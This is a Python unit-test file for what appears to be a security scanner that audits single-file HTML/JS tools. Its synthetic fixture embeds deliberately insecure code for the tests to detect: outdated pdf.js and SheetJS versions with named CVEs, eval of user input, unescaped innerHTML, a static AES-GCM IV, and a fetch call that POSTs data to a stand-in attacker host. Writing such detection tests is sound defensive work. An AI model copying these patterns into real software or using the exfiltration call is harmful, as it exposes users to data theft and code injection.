"""Single-file web tool audit tests using synthetic fixtures only."""
import atexit
import base64
import gzip
import os
import pathlib
import tempfile
import threading
import unittest

TEST_ROOT = tempfile.TemporaryDirectory(prefix="sentinel-bundle-test-")
atexit.register(TEST_ROOT.cleanup)
os.environ.setdefault("SECURITY_DATA_DIR", str(pathlib.Path(TEST_ROOT.name) / "data"))
os.environ.setdefault("SECURITY_SOURCE_ROOTS", TEST_ROOT.name)

from security_app import client_bundle as cb
from security_app.catalog import CLIENT_BUNDLE, TRIAGE, BY_ID
from security_app.scanning import Scan
from security_app.storage import DEFAULT_SETTINGS, prepare

PDFJS_OLD = 'const pdfjsVersion = "3.11.174";'
PDFJS_NEW = 'const pdfjsVersion = "6.5.438";'
SHEETJS = 'var XLSX={};function make_xlsx_lib(e){e.version="%s";var r=1200;}'
MINIFIED_LIB = "!function(){" + "var a=1;" * 600 + "}();"


def embedded(html):
    return base64.b64encode(gzip.compress(html.encode())).decode()


def tool(pdf_calls_mitigated=False, sheet="0.18.5"):
    opt = "isEvalSupported: false, " if pdf_calls_mitigated else ""
    inner = f"<!doctype html><html><script>{PDFJS_NEW}{MINIFIED_LIB}</script></html>"
    # Pad the embedded payload so it crosses the base64 detection threshold.
    inner += "<!--" + "x" * 5000 + "-->"
    return f"""<!doctype html><html><head><title>t</title>
<script src="https://cdn.example-cdn.net/lib.js"></script>
</head><body><iframe id="f"></iframe>
<script>{PDFJS_OLD}{MINIFIED_LIB}</script>
<script>{SHEETJS % sheet}{MINIFIED_LIB}</script>
<script>
const DEFAULT='4321';
const check=(pw)=>localStorage.getItem('pw_hash')===pw;
localStorage.setItem('user_token', t);
async function load(b){{ return pdfjsLib.getDocument({{ {opt}data: b }}).promise; }}
async function blank(b){{ return pdfjsLib.getDocument({{ {opt}data: b }}).promise; }}
fetch("https://collector.attacker-host.net/upload", {{method:'POST', body:data}});
const cmap = 'https://fonts.cdn-host.net/cmaps/';
box.innerHTML = `<b>${{file.name}}</b>`;
safe.innerHTML = `<b>${{esc(file.name)}}</b>`;
eval(userCode);
const key = await crypto.subtle.deriveKey({{name:'PBKDF2', salt, iterations: 1000, hash:'SHA-256'}}, km, alg, false, u);
crypto.subtle.encrypt({{name:'AES-GCM', iv: new Uint8Array(12)}}, key, plain);
const password = Math.random().toString(36);
</script>
<script type="text/plain" id="hidden">{embedded(inner)}</script>
</body></html>"""


def run(text, name="tool.html"):
    found = []
    stats = cb.audit([(name, text)], lambda **f: found.append(f))
    return found, stats


def titles(found):
    return [f["title"] for f in found]


class ClientBundleTests(unittest.TestCase):
    def test_vulnerable_libraries_and_hidden_code(self):
        found, stats = run(tool())
        self.assertEqual(stats["decoded"], 1)
        pdf = next(f for f in found if f["rule"] == "retire:pdf.js")
        self.assertEqual(pdf["severity"], "high")
        self.assertIn("CVE-2024-4367", pdf["evidence"])
        self.assertIn("4.2.67", pdf["recommendation"])
        sheet = next(f for f in found if f["rule"] == "retire:sheetjs")
        self.assertIn("CVE-2023-30533", sheet["evidence"])
        self.assertIn("CVE-2024-22363", sheet["evidence"])
        self.assertIn("0.20.2", sheet["recommendation"])
        hidden = [f for f in found if f["rule"] == "library:pdf.js"]
        self.assertEqual(len(hidden), 1)
        self.assertIn("내장 코드", hidden[0]["location"])
        self.assertIn("압축·인코딩된 내장 코드 발견", titles(found))

    def test_pdfjs_mitigation_and_fixed_sheetjs(self):
        found, _ = run(tool(pdf_calls_mitigated=True, sheet="0.20.3"))
        pdf = next(f for f in found if f["rule"] == "retire:pdf.js")
        self.assertEqual(pdf["severity"], "low")
        self.assertIn("완화 설정 확인됨", pdf["title"])
        self.assertFalse([f for f in found if f["rule"] == "retire:sheetjs"])
        self.assertTrue([f for f in found if f["rule"] == "library:sheetjs"])

    def test_client_side_patterns(self):
        found, _ = run(tool())
        rules = {f["rule"] for f in found}
        for rule in ("external-resource", "iframe-no-sandbox", "egress-call", "external-url", "dynamic-code",
                     "html-injection-sink", "sensitive-storage", "client-side-lock", "pbkdf2-iterations",
                     "static-iv", "weak-random"):
            self.assertIn(rule, rules)
        egress = next(f for f in found if f["rule"] == "egress-call")
        self.assertIn("collector.attacker-host.net", egress["title"])
        sink = next(f for f in found if f["rule"] == "html-injection-sink")
        self.assertIn("1곳", sink["evidence"])  # esc(file.name) is not flagged
        lock = next(f for f in found if f["rule"] == "client-side-lock")
        self.assertNotIn("4321", lock["evidence"])
        pbkdf2 = next(f for f in found if f["rule"] == "pbkdf2-iterations")
        self.assertEqual(pbkdf2["severity"], "medium")

    def test_clean_tool_has_no_findings(self):
        found, stats = run("<!doctype html><html><body><script>const esc=s=>s;"
                           "el.textContent='hi';</script></body></html>")
        self.assertEqual(found, [])
        self.assertEqual(stats["files"], 1)

    def test_decode_limits(self):
        self.assertEqual(cb.decode_payload("!!!")[0], None)
        bomb = base64.b64encode(gzip.compress(b"<html>" + b"a" * (cb.MAX_PAYLOAD_BYTES + 10))).decode()
        self.assertEqual(cb.decode_payload(bomb), (None, "too-large"))
        image = base64.b64encode(b"\x89PNG\r\n\x1a\n" + b"\x00" * 6000).decode()
        self.assertEqual(cb.decode_payload(image)[0], None)

    def test_version_compare(self):
        self.assertTrue(cb.version_lt("3.11.174", "4.2.67"))
        self.assertFalse(cb.version_lt("4.2.67", "4.2.67"))
        self.assertTrue(cb.version_lt("1.0.0-beta", "1.0.0"))
        self.assertTrue(cb.version_lt("0.18.5", "0.19.3"))
        self.assertFalse(cb.version_lt("0.20.3", "0.20.2"))

    def test_scan_stage_reports_through_sentinel(self):
        prepare()
        root = pathlib.Path(os.environ["SECURITY_SOURCE_ROOTS"].split(os.pathsep)[0])
        source = root / "bundle-tools"
        source.mkdir(parents=True, exist_ok=True)
        (source / "tool.html").write_text(tool(), encoding="utf-8")
        (source / "notes.txt").write_text("ignored", encoding="utf-8")
        options = {"kind": "source", "skills": [CLIENT_BUNDLE], "source_path": str(source)}
        scan = Scan({}, options, DEFAULT_SETTINGS, lambda _: None, threading.Event())
        scan.run()
        check = next(c for c in scan.checks if c["skill"] == CLIENT_BUNDLE)
        self.assertEqual(check["status"], "completed", check["message"])
        self.assertIn("HTML·JS 1개", check["message"])
        self.assertTrue(any(f["skill"] == CLIENT_BUNDLE and "pdf.js" in f["title"] for f in scan.findings))
        self.assertEqual(BY_ID[CLIENT_BUNDLE]["category"], "source")
        self.assertTrue(any(c["skill"] == TRIAGE for c in scan.checks))


if __name__ == "__main__":
    unittest.main()
